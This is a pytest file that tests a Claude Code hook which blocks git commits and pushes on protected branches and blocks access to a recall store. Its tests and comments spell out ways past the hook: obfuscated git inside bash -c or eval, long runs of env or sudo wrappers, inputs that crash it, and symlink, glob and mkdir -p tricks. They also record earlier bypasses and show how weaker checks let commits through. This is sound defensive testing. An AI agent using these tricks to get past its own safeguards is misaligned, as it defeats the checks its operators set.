        assert words == before, words


def test_a_run_of_bang_words_is_linear(guard_module) -> None:
    """Issue #179: a segment opening with n `!` words cost time quadratic in
    n, and a hook past its timeout lets the call through. The bound is
    generous: at this size the strip, the git reading and the rebinding scan
    took tens of seconds before, and a second or two now. It counts CPU
    seconds, and the best of a few tries counts."""
    n = 50_000

    def read() -> None:
        assert guard_module._strip_leading_noise(["!"] * n + ["git", "x"]) == ["git", "x"]
        assert guard_module._git_writes("! " * n + _V + " -m x") == {"commit"}
        assert not guard_module._command_rebinds("! " * n + "ls")

    spent = _cpu_seconds_per_try(guard_module, read, 10.0)
    assert min(spent) < 10.0, f"CPU seconds per try: {spent}"


def test_a_short_run_of_exec_wrappers_is_read_through(guard_module) -> None:
    """The bound reaches no further than it must: a run of _MAX_WRAPPERS
    wrappers is read through to its head, whether that is a git write or a
    command that is no git."""
    limit = guard_module._MAX_WRAPPERS
    assert guard_module._git_writes("env " * limit + _V + " -m x") == {"commit"}
    assert guard_module._git_writes("nice -n 1 " * limit + _V + " -m x") == {"commit"}
    assert guard_module._git_writes("env " * limit + "ls") == set()
    assert guard_module._git_writes("sudo -u u " * limit + "git status") == set()


def test_a_long_run_of_exec_wrappers_fails_closed(tmp_path: Path, guard_module) -> None:
    """Issue #179 follow-up: each exec wrapper ahead of the head was read by a
    recursive call, so a run of about a thousand (`env env ... git commit`)
    overflowed Python's recursion limit, the hook exited 1 with no decision
    and the commit went through every git gate. The wrappers are read in a
    bounded loop now, and past _MAX_WRAPPERS the segment counts as both verbs,
    whatever follows them."""
    protected = _protected_repo(tmp_path)
    code, out = _run_hook(_bash_event(protected, "env " * 2000 + _V + " -m x"), protected)
    assert code == 2
    assert "Protected-branch" in _reason(out)

    limit = guard_module._MAX_WRAPPERS
    assert guard_module._git_writes("env " * (limit + 1) + _V + " -m x") == {"commit", "push"}
    assert guard_module._git_writes("nice " * 5000 + _V + " -m x") == {"commit", "push"}
    assert guard_module._git_writes("sudo -u u " * 5000 + "git status") == {"commit", "push"}
    assert guard_module._git_writes("env " * (limit + 1) + "ls") == {"commit", "push"}
    assert guard_module._git_writes("env " * (limit + 1)) == {"commit", "push"}


# What a run of wrappers can run: a git that bash spells only once it removes
# quotes or a backslash, behind a nested shell, an `eval` or as the head itself
# (`GIT` runs git on a case-insensitive file system), a literal git write or
# read, and commands that are no git. The 3.2.0 reading, a recursion, read each
# of them through any number of wrappers, until about a thousand overflowed it.
_BEHIND_WRAPPERS = (
    "bash -c 'g\"\"it commit -m x'",
    "bash -c 'g\\it commit -m x'",
    "bash -c 'gi\"\"t push origin main'",
    "eval 'g\"\"it commit -m x'",
    "eval 'g\"\"it ci'",
    "G''IT commit -m x",
    "bash -c 'git commit -m x'",
    _V + " -m x",
    "git push",
    "git status",
    "ls",
    "",
)


@pytest.mark.parametrize("wrapper", ["env ", "command ", "nice -n 1 ", "sudo -u u "])
def test_the_wrapper_bound_reads_no_write_as_less(guard_module, wrapper: str) -> None:
    """Every command the unbounded reading denied is still denied. Within the
    bound a run of wrappers reads as one wrapper does; past it the segment
    counts as both verbs, a superset of what one wrapper reads. The bound's
    first form searched the words past it for a literal `git`, so a git bash
    spells only once it removes quotes read as no write there, and a commit
    the unbounded reading denied went through."""
    limit = guard_module._MAX_WRAPPERS
    for payload in _BEHIND_WRAPPERS:
        one = guard_module._git_writes(wrapper + payload)
        for n in (2, limit):
            assert guard_module._git_writes(wrapper * n + payload) == one, (n, payload)
        for n in (limit + 1, limit + 2, 100, 990):
            assert guard_module._git_writes(wrapper * n + payload) == {"commit", "push"}, (n, payload)


def test_past_the_wrapper_bound_a_git_bash_unquotes_is_denied(tmp_path: Path, guard_module) -> None:
    """Through the real hook: one wrapper past the bound, a commit or push whose
    git bash spells only once it removes quotes is denied on a protected
    branch, as the unbounded reading denied it."""
    protected = _protected_repo(tmp_path)
    over = guard_module._MAX_WRAPPERS + 1
    for command in ("env " * over + "bash -c 'g\"\"it commit -m x'", "command " * over + "eval 'g\"\"it push'"):
        code, out = _run_hook(_bash_event(protected, command), protected)
        assert code == 2, command
        assert "Protected-branch" in _reason(out)


# The bound's verdict, and its first form's: a search of the unread words for a
# literal `git`, which hands a segment without one to the matches-anywhere
# scan.
_WRAPPER_BOUND_VERDICT = "        if wrappers > _MAX_WRAPPERS:\n            return set(_UNRESOLVED_VERBS)\n"
_WRAPPER_BOUND_GIT_SEARCH = (
    "        if wrappers > _MAX_WRAPPERS:\n"
    "            return set(_UNRESOLVED_VERBS) if any(_GIT_WORD.search(t) for t in tokens) else None\n"
)


def test_mutant_searching_past_the_bound_for_a_git_lets_the_commit_through(tmp_path: Path, guard_module) -> None:
    """Twin: past the bound, search the unread words for a `git` instead of
    counting both verbs, and the protected-branch commit above goes through."""
    mutant = _write_mutant(tmp_path, "bound_git_search", _WRAPPER_BOUND_VERDICT, _WRAPPER_BOUND_GIT_SEARCH)
    protected = _protected_repo(tmp_path)
    command = "env " * (guard_module._MAX_WRAPPERS + 1) + "bash -c 'g\"\"it commit -m x'"
    code, out = _run_mutant_hook(mutant, _bash_event(protected, command), protected)
    assert code == 0
    assert out is None


def test_a_run_past_the_wrapper_bound_is_read_in_linear_time(guard_module) -> None:
    """The bound's first form handed a run past it with no `git` word left in
    it to the matches-anywhere scan, which restarts at every `git` word in
    the segment, so `--git` words ahead of the run cost time quadratic in
    their number (tens of seconds at this size) where the unbounded reading
    took linear time. Past the bound the reading decides on its own now. It
    counts CPU seconds, and the best of a few tries counts."""
    command = "env" + " --git" * 8000 + " env" * (guard_module._MAX_WRAPPERS + 1) + " ls"

    def read() -> None:
        assert guard_module._git_writes(command) == {"commit", "push"}

    spent = _cpu_seconds_per_try(guard_module, read, 10.0)
    assert min(spent) < 10.0, f"CPU seconds per try: {spent}"


def test_the_wrapper_bound_is_one_constant_beside_the_wrappers(guard_module) -> None:
    """The git reading and the rebinding scan read one bound, defined with the
    wrappers it bounds, not in the recall section."""
    source = HOOK.read_text(encoding="utf-8")
    assert source.count("\n_MAX_WRAPPERS = ") == 1
    assert source.index("\n_EXEC_WRAPPERS = ") < source.index("\n_MAX_WRAPPERS = ")
    assert source.index("\n_MAX_WRAPPERS = ") < source.index("\n_SHELL_WRAPPERS = ")
    assert guard_module._MAX_WRAPPERS == 32


# A classifier that raises: the shape of any exception left on the git path.
_CLASSIFY_BODY = (
    "    scope = _CommandScope(command)\n"
    "    return _command_write_verbs(command, 0, scope), list(scope.unknown)\n"
)
_CLASSIFY_RAISES = '    raise LookupError("mutant: the classifier raised")\n'
_CLASSIFY_CALL = "        verbs, unknown = _classify(command)\n"


def _classify_catch(src: str) -> str:
    """The try/except around the classifier in main(), exactly as it sits there."""
    start = src.index("    try:\n" + _CLASSIFY_CALL)
    end = src.index("    if not verbs:\n", start)
    return src[start:end]


def test_a_command_the_guard_cannot_classify_is_denied(tmp_path: Path) -> None:
    """A classifier that raises would end the hook with no decision, and the
    command would go through every git gate; the guard denies it instead,
    whatever it holds and whatever branch it runs on, and names the error."""
    mutant = _write_mutant(tmp_path, "classify_raises", _CLASSIFY_BODY, _CLASSIFY_RAISES)
    repo, impl = _green_story_repo(tmp_path, stage=True)
    env = {"ULTRACODE_IMPL_ARTIFACTS": str(impl)}
    for command in (_V + " -m x", "git status"):
        code, out = _run_mutant_hook(mutant, _bash_event(repo, command), repo, env)
        assert code == 2, command
        reason = _reason(out)
        assert reason.startswith("Commit/push guard: refusing this Bash command")
        assert "(LookupError)" in reason
        assert "failing closed" in reason

    # Control: the shipped hook lets the same green commit through.
    code, out = _run_hook(_bash_event(repo, _V + " -m x"), repo, env)
    assert code == 0
    assert out is None


def test_mutant_without_the_classify_catch_loses_its_reason_then_its_decision(tmp_path: Path) -> None:
    """Twin: drop the catch, and the same raising classifier is denied only by
    main()'s catch-all, whose reason says nothing of the git checks the
    command skipped; that reason is what the classifier's own catch adds.
    Drop the catch-all too, and the hook exits 1 with no decision on a
    protected branch, which the client reads as no objection."""
    src = _hook_source()
    catch = _classify_catch(src)
    edits = [(_CLASSIFY_BODY, _CLASSIFY_RAISES), (catch, "    verbs, unknown = _classify(command)\n")]
    mutant = _write_mutant_multi(tmp_path, "no_classify_catch", edits)
    protected = _protected_repo(tmp_path)
    code, out = _run_mutant_hook(mutant, _bash_event(protected, _V + " -m x"), protected)
    assert code == 2
    reason = _reason(out)
    assert reason.startswith(_CATCH_ALL_PREFIX)
    assert "(LookupError: mutant: the classifier raised)" in reason
    assert "Commit/push guard" not in reason

    bare = _write_mutant_multi(tmp_path, "no_classify_catch_no_catch_all", [*edits, _no_catch_all(src)])
    code, out = _run_mutant_hook(bare, _bash_event(protected, _V + " -m x"), protected)
    assert code == 1
    assert out is None


def test_a_story_pointer_that_is_not_utf8_denies_the_commit(tmp_path: Path) -> None:
    """A `.current-story` holding bytes that are not UTF-8 raised out of the
    tests-ran gate, so the hook exited 1 with no decision and the commit went
    through. It now names no story, and the gate denies."""
    repo, impl = _green_story_repo(tmp_path, stage=True)
    env = {"ULTRACODE_IMPL_ARTIFACTS": str(impl)}
    code, out = _run_hook(_bash_event(repo, _V + " -m x"), repo, env)
    assert code == 0, "control: the readable pointer lets the green commit through"

    (impl / ".current-story").write_bytes(b"\xff\xfeSTORY-1\n")
    code, out = _run_hook(_bash_event(repo, _V + " -m x"), repo, env)
    assert code == 2
    assert "Tests-ran guard" in _reason(out)
    assert "(unknown)" in _reason(out)


# A NUL byte in a test-file path the checklist lists: git cannot take the path
# as an argument, so the un-skip check raised (ValueError) instead of deciding.
_NUL_LISTED = "\n  - 'tests/acceptance/a\x00b.spec.ts'"


# What a NUL in a path raises, worded per platform: "embedded null byte" on
# POSIX, "embedded null character" on Windows.
_NUL_ERROR = r"\(ValueError: embedded null (byte|character)\)"


def _nul_listed_repo(tmp_path: Path) -> tuple[Path, dict]:
    repo, impl, tests_root = _production_repo(
        tmp_path,
        staged={_ACCEPTANCE_REL: _CLEAN_ACCEPTANCE},
        checklist=_listed_checklist(_NUL_LISTED),
    )
    return repo, _production_env(impl, tests_root)


def test_a_git_write_whose_checks_raise_is_denied(tmp_path: Path) -> None:
    """An error raised inside the checks a git write must pass ended the hook
    with no decision, so the commit went past every check still to run. It is
    denied now, naming the error. A command that is no git write never reaches
    those checks, so the same broken checklist leaves it alone."""
    repo, env = _nul_listed_repo(tmp_path)
    code, out = _run_hook(_commit_event(repo), repo, env)
    assert code == 2
    reason = _reason(out)
    assert reason.startswith("Commit/push guard: refusing this `git commit`, because checking it raised")
    assert re.search(_NUL_ERROR, reason)
    assert "failing closed" in reason

    code, out = _run_hook(_bash_event(repo, "ls -la"), repo, env)
    assert code == 0
    assert out is None

    # Control: the same checklist with the path written plainly lets the
    # green commit through, so the deny above is the error's.
    (Path(env["ULTRACODE_TEST_ARTIFACTS"]) / _CHECKLIST_NAME).write_text(_listed_checklist(_LISTED_BLOCK))
    code, out = _run_hook(_commit_event(repo), repo, env)
    assert code == 0
    assert out is None


# The catch around the checks in main(), from its `try:` to the end of main().
_CHECKS_CALL = "    _git_write_gates(cwd, verbs, unknown)\n"


def _checks_catch(src: str) -> str:
    start = src.index("    try:\n    " + _CHECKS_CALL)
    end = src.index("\n\n\ndef _git_write_gates(", start)
    return src[start : end + 1]


def test_mutant_without_the_checks_catch_loses_its_reason_then_its_decision(tmp_path: Path) -> None:
    """Twin: drop the catch around the checks, and the same commit is denied
    only by main()'s catch-all, whose reason names neither the git write nor
    the checks it skipped. Drop the catch-all too, and the commit exits 1
    with no decision, which the client reads as no objection."""
    src = _hook_source()
    edits = [(_checks_catch(src), _CHECKS_CALL)]
    mutant = _write_mutant_multi(tmp_path, "no_checks_catch", edits)
    repo, env = _nul_listed_repo(tmp_path)
    code, out = _run_mutant_hook(mutant, _commit_event(repo), repo, env)
    assert code == 2
    reason = _reason(out)
    assert reason.startswith(_CATCH_ALL_PREFIX)
    assert re.search(_NUL_ERROR, reason)
    assert "git commit" not in reason

    bare = _write_mutant_multi(tmp_path, "no_checks_catch_no_catch_all", [*edits, _no_catch_all(src)])
    code, out = _run_mutant_hook(bare, _commit_event(repo), repo, env)
    assert code == 1
    assert out is None


# --- Every other error the guard raises denies -------------------------------
#
# An error no narrower catch handles ended the hook with exit 1 and no
# decision, which Claude Code reads as no objection (unless the hook entry
# carries `"onFailure": "block"`), so the call ran unchecked. main() now
# denies on any of them and names the error, so the guard exits 0 or 2 only.

_CATCH_ALL_PREFIX = "UltraCode-Goal guard: refusing this tool call, because the guard raised an error"
_NOT_AN_OBJECT_PREFIX = "UltraCode-Goal guard: refusing this tool call, because the hook event on stdin is a JSON "
_TOOL_INPUT_PREFIX = "Commit/push guard: refusing this Bash command, because its tool_input is a JSON "
_DEEP = "[" * 100000 + "]" * 100000


def _no_catch_all(src: str) -> tuple[str, str]:
    """The edit that strips main()'s catch-all, leaving a bare `_decide()`."""
    start = src.index("    try:\n        _decide()\n")
    end = src.index("\n\n\ndef _decide(", start)
    return src[start:end], "    _decide()"


# Where Python stops reading nested JSON depends on the stack from 3.14 on:
# 3.11 to 3.13 raise RecursionError at the recursion limit whatever the stack,
# while the C decoder of 3.14 and later reads on until the C stack nears its
# end, so under `ulimit -s unlimited` it reads `_DEEP` whole. The hook is
# started with its stack capped at 8 MB, the usual Linux default, so `_DEEP`
# is past what Python reads on every version and machine.
_STACK_CAP = 8 * 1024 * 1024


def _cap_the_stack() -> None:
    """Run in the child before exec: lower its soft stack limit to the cap."""
    soft, hard = resource.getrlimit(resource.RLIMIT_STACK)
    if soft == resource.RLIM_INFINITY or soft > _STACK_CAP:
        resource.setrlimit(resource.RLIMIT_STACK, (_STACK_CAP, hard))


# Windows has no resource module, and its stack size is set in the executable.
_STACK_CAPPED: dict = {"preexec_fn": _cap_the_stack} if resource is not None else {}


def _raw_proc(hook_path: Path, stdin: str, cwd: Path) -> subprocess.CompletedProcess:
    """Run a copy of the hook on stdin as given, which need not be an object,
    with its stack capped."""
    return subprocess.run(
        [sys.executable, str(hook_path)],
        input=stdin,
        cwd=cwd,
        capture_output=True,
        text=True,
        env=dict(os.environ),
        **_STACK_CAPPED,
    )


def _bash_raw(cwd: Path, tool_input: str) -> str:
    return '{"tool_name": "Bash", "tool_input": %s, "cwd": %s}' % (tool_input, json.dumps(str(cwd)))


_CRAFTED_STDIN = [
    pytest.param(lambda cwd: "[]", _NOT_AN_OBJECT_PREFIX + "array, not an object", id="event-array"),
    pytest.param(lambda cwd: "null", _NOT_AN_OBJECT_PREFIX + "null, not an object", id="event-null"),
    pytest.param(lambda cwd: '"Bash"', _NOT_AN_OBJECT_PREFIX + "string, not an object", id="event-string"),
    pytest.param(lambda cwd: "7", _NOT_AN_OBJECT_PREFIX + "number, not an object", id="event-number"),
    pytest.param(
        lambda cwd: _bash_raw(cwd, json.dumps(_V + " -m x")),
        _TOOL_INPUT_PREFIX + "string, not an object",
        id="tool-input-string",
    ),
    pytest.param(
        lambda cwd: _bash_raw(cwd, json.dumps([_V + " -m x"])),
        _TOOL_INPUT_PREFIX + "array, not an object",
        id="tool-input-array",
    ),
    pytest.param(lambda cwd: _DEEP, _CATCH_ALL_PREFIX + " while deciding on it (RecursionError: ", id="deep-array"),
    pytest.param(
        lambda cwd: _bash_raw(cwd, '{"command": "ls", "x": %s}' % _DEEP),
        _CATCH_ALL_PREFIX + " while deciding on it (RecursionError: ",
        id="deep-inside-the-event",
    ),
    pytest.param(
        lambda cwd: '{"tool_name": "Read", "tool_input": {"file_path": "a"}, "cwd": 5}',
        _CATCH_ALL_PREFIX + " while deciding on it (TypeError: ",
        id="cwd-not-a-string",
    ),
]


@pytest.mark.parametrize("stdin,expected", _CRAFTED_STDIN)
def test_an_event_the_guard_cannot_read_is_denied_with_a_reason(
    tmp_path: Path, monkeypatch, stdin, expected: str
) -> None:
    """Each of these exited 1 with a traceback and no decision, so Claude Code
    let the call run. Each is denied now: exit 2, the deny JSON on stdout,
    and the same reason on stderr. A cwd that is not a string fails while
    the guard locates the implementation artifacts, before the recall
    gate's own catch, so ULTRACODE_IMPL_ARTIFACTS must be unset to reach it."""
    monkeypatch.delenv("ULTRACODE_IMPL_ARTIFACTS", raising=False)
    proc = _raw_proc(HOOK, stdin(tmp_path), tmp_path)
    assert proc.returncode == 2, proc.stderr
    decision = json.loads(proc.stdout)["hookSpecificOutput"]
    assert decision["permissionDecision"] == "deny"
    assert decision["permissionDecisionReason"].startswith(expected)
    assert "failing closed" in decision["permissionDecisionReason"]
    assert decision["permissionDecisionReason"] in proc.stderr
    assert "Traceback" not in proc.stderr


@pytest.mark.parametrize(
    "stdin",
    [
        pytest.param("{}", id="empty-object"),
        pytest.param('{"tool_name": "Bash", "tool_input": []}', id="bash-input-empty-array"),
        pytest.param('{"tool_name": "Bash", "tool_input": null}', id="bash-input-null"),
        pytest.param('{"tool_name": "Read", "tool_input": "a"}', id="read-input-string"),
    ],
)
def test_the_inputs_the_guard_already_decided_on_keep_their_allow(tmp_path: Path, monkeypatch, stdin: str) -> None:
    """Control: the catch-all changes only what crashed. These never did: an
    empty JSON object, a Bash input with no command in it, and a tool other
    than Bash with no latch present, whose input it does not read. Empty input
    and input that is not JSON are refused now, as Claude Code always sends a
    JSON object (tests/test_hook_input_and_locale.py)."""
    monkeypatch.delenv("ULTRACODE_IMPL_ARTIFACTS", raising=False)
    proc = _raw_proc(HOOK, stdin, tmp_path)
    assert proc.returncode == 0, proc.stderr
    assert proc.stdout == ""


def test_mutant_without_the_catch_all_ends_with_no_decision(tmp_path: Path, monkeypatch) -> None:
    """Twin: strip main()'s catch-all, and the deepest of those inputs exits 1
    with a traceback and nothing on stdout, which the client reads as no
    objection. The explicit checks for a non-object event and tool_input
    still deny, so only the catch-all decides on the rest."""
    monkeypatch.delenv("ULTRACODE_IMPL_ARTIFACTS", raising=False)
    mutant = _write_mutant(tmp_path, "no_catch_all", *_no_catch_all(_hook_source()))
    for stdin in (_DEEP, '{"tool_name": "Read", "tool_input": {}, "cwd": 5}'):
        proc = _raw_proc(mutant, stdin, tmp_path)
        assert proc.returncode == 1, stdin[:40]
        assert proc.stdout == ""
        assert "Traceback" in proc.stderr
    proc = _raw_proc(mutant, "[]", tmp_path)
    assert proc.returncode == 2
    assert _reason(json.loads(proc.stdout)).startswith(_NOT_AN_OBJECT_PREFIX)


def test_the_guard_exits_0_or_2_and_nothing_else() -> None:
    """Every exit the guard makes is a literal 0 (allow) or 2 (deny): an exit
    code of any other value would read as a hook failure, not a decision."""
    tree = ast.parse(_hook_source())
    codes = []
    for node in ast.walk(tree):
        if isinstance(node, ast.Call) and isinstance(node.func, ast.Attribute):
            owner = node.func.value
            if isinstance(owner, ast.Name) and (owner.id, node.func.attr) in {("sys", "exit"), ("os", "_exit")}:
                assert len(node.args) == 1 and isinstance(node.args[0], ast.Constant), ast.unparse(node)
                codes.append(node.args[0].value)
        if isinstance(node, ast.Raise) and node.exc is not None and "SystemExit" in ast.unparse(node.exc):
            raise AssertionError(f"a raw SystemExit: {ast.unparse(node)}")
    assert sorted(set(codes)) == [0, 2]


# Branch names the platform's decoding cannot read: a byte that is not UTF-8
# (POSIX only, since Windows keeps ref names as UTF-16 file names), and a UTF-8
# name that Windows' ANSI code page lacks.
_UNDECODABLE_BRANCHES = [
    pytest.param(
        "release-\udcff",
        marks=pytest.mark.skipif(sys.platform == "win32", reason="Windows ref names are UTF-16 file names"),
        id="not-utf8",
    ),
    pytest.param("release-Ł", id="utf8-outside-cp1252"),
]

# The locale the hook runs under: the one the tests run under. Under a
# filesystem encoding that is not UTF-8 (the C locale with Python's UTF-8 mode
# off, say) the guard refuses every call before it reads a branch
# (tests/test_hook_input_and_locale.py).
_HOOK_LOCALES = [
    pytest.param({}, id="inherited-locale"),
]


@pytest.mark.parametrize("hook_locale", _HOOK_LOCALES)
@pytest.mark.parametrize("branch", _UNDECODABLE_BRANCHES)
def test_a_branch_name_the_platform_cannot_decode_is_still_read(
    tmp_path: Path, branch: str, hook_locale: dict[str, str]
) -> None:
    """The branch probe decoded git's output the platform's way, so a branch
    name it could not decode raised before any check ran: the hook made no
    decision, and the commit went through. Read as UTF-8 instead, a non-ASCII
    name differed, under a locale that is not UTF-8, from the same bytes the
    environment decodes the locale's way, so a push on that protected branch
    went through. The name is decoded as the environment is now, so in either
    locale it matches the protected list that names it, and off that list the
    commit meets the tests-ran check."""
    try:
        os.fsencode(branch)
    except UnicodeEncodeError:
        pytest.skip("this locale cannot hand the name to git or to the hook's environment")
    repo = tmp_path / "repo"
    repo.mkdir()
    _init_repo(repo, branch)
    for event in (_commit_event(repo), _commit_event(repo, "git push origin HEAD")):
        code, out = _run_hook(event, repo, {**hook_locale, "ULTRACODE_PROTECTED_BRANCHES": branch})
        assert code == 2
        assert "Protected-branch" in _reason(out)

    code, out = _run_hook(_commit_event(repo), repo, {**hook_locale, "ULTRACODE_PROTECTED_BRANCHES": "main"})
    assert code == 2
    assert "Tests-ran guard" in _reason(out)


# Where SECURITY.md lists the failure behavior, it says what the classifier
# does with a command it cannot read, where the wrapper bound starts, and what
# an error in the checks of a git write does.
_SECURITY_CLASSIFY_FAILS_CLOSED = (
    "The reading of a Bash command that invariants 1 to 5 share fails closed too: a command the guard "
    "cannot classify, because reading it raised an error, is denied on any branch, and a segment that "
    "puts more than 32 exec wrappers (`env`, `nice`, `sudo`, and the others) ahead of its command counts "
    "as both a commit and a push, whatever that command is."
)
_SECURITY_CHECKS_FAIL_CLOSED = (
    "So do their checks: an error raised while checking a commit or push (a NUL byte in a test-file "
    "path the checklist lists, say) denies it."
)
_SECURITY_POINTER_FAILS_CLOSED = "an unreadable marker or story pointer (`.current-story`)"
_SECURITY_FAIL_CLOSED_CLAUSES = (
    _SECURITY_CLASSIFY_FAILS_CLOSED,
    _SECURITY_CHECKS_FAIL_CLOSED,
    _SECURITY_POINTER_FAILS_CLOSED,
)


def _security_states_the_classifier_fails_closed(text: str) -> bool:
    flat = " ".join(text.split())
    return all(clause in flat for clause in _SECURITY_FAIL_CLOSED_CLAUSES)


def test_security_md_lists_the_classifier_and_the_pointer_as_failing_closed() -> None:
    assert _security_states_the_classifier_fails_closed((_REPO_ROOT / "SECURITY.md").read_text(encoding="utf-8"))


@pytest.mark.parametrize("clause", _SECURITY_FAIL_CLOSED_CLAUSES)
def test_security_predicate_rejects_a_dropped_clause(clause: str) -> None:
    """Twin: the predicate rejects SECURITY.md with any rule taken out."""
    live = " ".join((_REPO_ROOT / "SECURITY.md").read_text(encoding="utf-8").split())
    mutant = live.replace(clause, "")
    assert mutant != live, "the mutant must actually change the text"
    assert not _security_states_the_classifier_fails_closed(mutant)


# --- #186: one long word -------------------------------------------------------
# shlex's read_token adds each character to its token with `self.token +=
# nextchar`, which copies the token every time, so one word of n characters
# cost time in n squared, and os.path.realpath, which the recall gate runs on
# every path a command names, hands the system the whole path so far at each
# of its components. A Bash command holding one word of about 2.5 MB kept the
# guard past Claude Code's 600 s hook timeout, and under the guard item's
# "onFailure": "block" Claude Code then refuses the call.

# The characters each lexer reading treats apart: blanks, quotes, the escape,
# shell punctuation, a `#`, a masked punctuation character as _mask_quoted
# writes it, and plain word characters.
_LEX_ALPHABET = (
    " ", "\t", "\r", "\n", "'", '"', "\\", ";", "&", "|", "(", ")",
    "<", ">", "#", "", "a", "b", "-", "=", "$", "`", "*",
)  # fmt: skip


def _shlex_reading(text: str, *, punctuation: bool, lexer_class) -> tuple[str, object]:
    """The words a lexer reads from text, configured as the guard configures
    it, or the error it raises."""
    if punctuation:
        lexer = lexer_class(text, posix=True, punctuation_chars="();<>|&\n")
        lexer.whitespace = " \t\r"
    else:
        lexer = lexer_class(text, posix=True)
    lexer.whitespace_split = True
    lexer.commenters = ""
    try:
        return "words", list(lexer)
    except ValueError as exc:
        return "error", str(exc)


def test_the_linear_lexer_reads_every_text_as_shlex_does(guard_module) -> None:
    """The guard's lexer is shlex's read_token with the token kept in a list.
    It must read every text exactly as the stdlib's does, in both readings
    the guard makes (shlex.split's, and the punctuation-mode one that splits
    segments), words and errors alike: every text of up to four characters
    over the first ten of the alphabet, and seeded random texts of up to
    forty over all of it."""
    import itertools
    import random
    import shlex

    texts = ["".join(chars) for size in range(5) for chars in itertools.product(_LEX_ALPHABET[:10], repeat=size)]
    rng = random.Random(186)
    texts += ["".join(rng.choice(_LEX_ALPHABET) for _ in range(rng.randint(5, 40))) for _ in range(10_000)]
    for text in texts:
        for punctuation in (False, True):
            ours = _shlex_reading(text, punctuation=punctuation, lexer_class=guard_module._Lexer)
            theirs = _shlex_reading(text, punctuation=punctuation, lexer_class=shlex.shlex)
            assert ours == theirs, (text, punctuation)
    assert guard_module._tokenize("a 'b c' d\\ e") == shlex.split("a 'b c' d\\ e")


def test_one_long_word_is_read_in_linear_time(guard_module) -> None:
    """Issue #186: at this size the stdlib lexer took about a minute for each
    reading, and these four calls make several. The bound is generous for a
    slow, busy runner; the readings take seconds. It counts CPU seconds, and
    the best of a few tries counts."""
    n = 1_000_000
    word = "a" * n

    def read() -> None:
        assert guard_module._tokenize(word) == [word]
        assert guard_module._quoted_segments("echo " + word) == [["echo", word]]
        assert guard_module._git_writes("echo " + word) == set()
        assert guard_module._git_writes(_V + " -m '" + word + "'") == {"commit"}

    spent = _cpu_seconds_per_try(guard_module, read, 120.0)
    assert min(spent) < 120.0, f"CPU seconds per try: {spent}"


def test_a_path_longer_than_the_bound_is_resolved_a_stretch_at_a_time(
    guard_module, monkeypatch, tmp_path: Path
) -> None:
    """os.path.realpath on a path of k components hands the system each prefix:
    time in k times the path's length. A path longer than _MAX_RESOLVED goes to
    realpath a stretch of whole names at a time, none longer than the bound,
    and on POSIX comes back as realpath gives it whole (on Windows realpath
    may refuse a path that long); a shorter one goes whole."""
    calls: list[str] = []
    real = os.path.realpath
    stretch = guard_module._realpath_stretch

    def counting(path, *args, **kwargs):
        calls.append(path)
        return real(path, *args, **kwargs)

    def counting_stretch(path):
        # Before Python 3.13 a stretch goes to realpath's own helper, which
        # also says whether realpath stopped at a loop.
        calls.append(path)
        return stretch(path)

    monkeypatch.setattr(guard_module.os.path, "realpath", counting)
    monkeypatch.setattr(guard_module, "_realpath_stretch", counting_stretch)
    bound = guard_module._MAX_RESOLVED
    long_path = os.path.join(str(tmp_path), *(["a"] * (bound // 2 + 1)))
    assert len(long_path) > bound
    resolved = guard_module._real(long_path)
    assert calls and all(len(call) <= bound for call in calls)
    if sys.platform != "win32":
        assert resolved == real(long_path)
    calls.clear()
    short_path = str(tmp_path / "a")
    guard_module._real(short_path)
    assert calls == [short_path]
    # A `..` that brings a long path back under the bound is applied first,
    # by abspath, so the deny side still resolves it.
    candidate = "a/" * (bound // 2) + "../" * (bound // 2) + "b"
    forms = guard_module._abs_forms(candidate, str(tmp_path), [], str(tmp_path))
    resolved = os.path.abspath(str(tmp_path / "b"))
    assert calls[-1] == resolved
    assert guard_module._fold(real(resolved)) in forms


def test_a_pinned_script_spelled_past_the_bound_is_not_exempt(guard_module, monkeypatch) -> None:
    """_is_pinned hands _real a path with its `..` steps still in it, which
    realpath would walk whole, in time in the square of its length. A
    spelling longer than _MAX_RESOLVED is never exempt, and never resolved."""
    pinned = guard_module._pinned_paths()[0]
    folder, name = os.path.split(pinned)
    count = guard_module._MAX_RESOLVED // 4
    spelled = os.path.join(folder, *(["a"] * count), *([os.pardir] * count), name)
    assert os.path.normcase(os.path.abspath(spelled)) in guard_module._pinned_scripts()
    assert guard_module._is_pinned(pinned)
    monkeypatch.setattr(guard_module, "_real", lambda path: pytest.fail(f"resolved a {len(path)}-character path"))
    assert not guard_module._is_pinned(spelled)


# A word longer than _MAX_RESOLVED can still name a file. The shell reads a
# glob of 33,000 `*` as the short name it matches before any system sees the
# path, and GNU `mkdir -p` walks a path one folder at a time, so neither is
# held to the length a system looks up whole. The 4.1.0 review found that a
# guard leaving such a word unresolved let through what v4.0.0 refused; each
# twin below is refused under the bound and past it. They run on POSIX, where
# the review reproduced them and realpath walks a path a name at a time;
# Windows looks a path up whole.
_POSIX_WALK = pytest.mark.skipif(
    sys.platform == "win32", reason="POSIX realpath walks a path a name at a time; Windows looks it up whole"
)


@_POSIX_WALK
def test_a_glob_past_the_bound_through_a_home_link_is_denied(store_world: _StoreWorld) -> None:
    """After `ln -s ~ H`, which the guard allows, bash prints the store for
    `cat H/.ultracode-goal/recall/<33,000 *>jsonl`."""
    _symlink_or_skip(store_world.cwd / "H", store_world.home)
    for stars in (1, 33_000):
        code, out = _bash(store_world, "cat H/.ultracode-goal/recall/" + "*" * stars + "jsonl")
        _assert_latch_denied(code, out, store_world.latch)


@_POSIX_WALK
def test_mkdir_p_past_the_bound_through_a_store_link_is_denied(store_world: _StoreWorld) -> None:
    """With L a link to the store, GNU `mkdir -p L/a/a/...` past the bound
    created 17,000 folders in it."""
    _symlink_or_skip(store_world.cwd / "L", store_world.store)
    for count in (16_000, 16_500):
        code, out = _bash(store_world, "mkdir -p L/" + "a/" * count)
        _assert_latch_denied(code, out, store_world.latch)


@_POSIX_WALK
def test_a_run_of_links_to_dot_past_the_bound_still_reaches_the_store(store_world: _StoreWorld) -> None:
    """realpath stops finding links once the path it has resolved so far is
    too long to look up, not the path as written: with `s` a link to `.`, the
    resolved path stays at the cwd however often `s/` repeats, so v4.0.0
    still followed L after 17,000 of them, and `mkdir -p` walks it the same
    way. Resolving only the first _MAX_RESOLVED characters as written would
    miss L. It is the store rule that refuses them, having followed L, not
    the cap on lookups below."""
    _symlink_or_skip(store_world.cwd / "s", Path("."))
    _symlink_or_skip(store_world.cwd / "L", store_world.store)
    for count in (16_000, 17_000):
        code, out = _bash(store_world, "mkdir -p " + "s/" * count + "L/a")
        reason = _assert_latch_denied(code, out, store_world.latch)
        assert f"names the recall store {store_world.store}" in reason


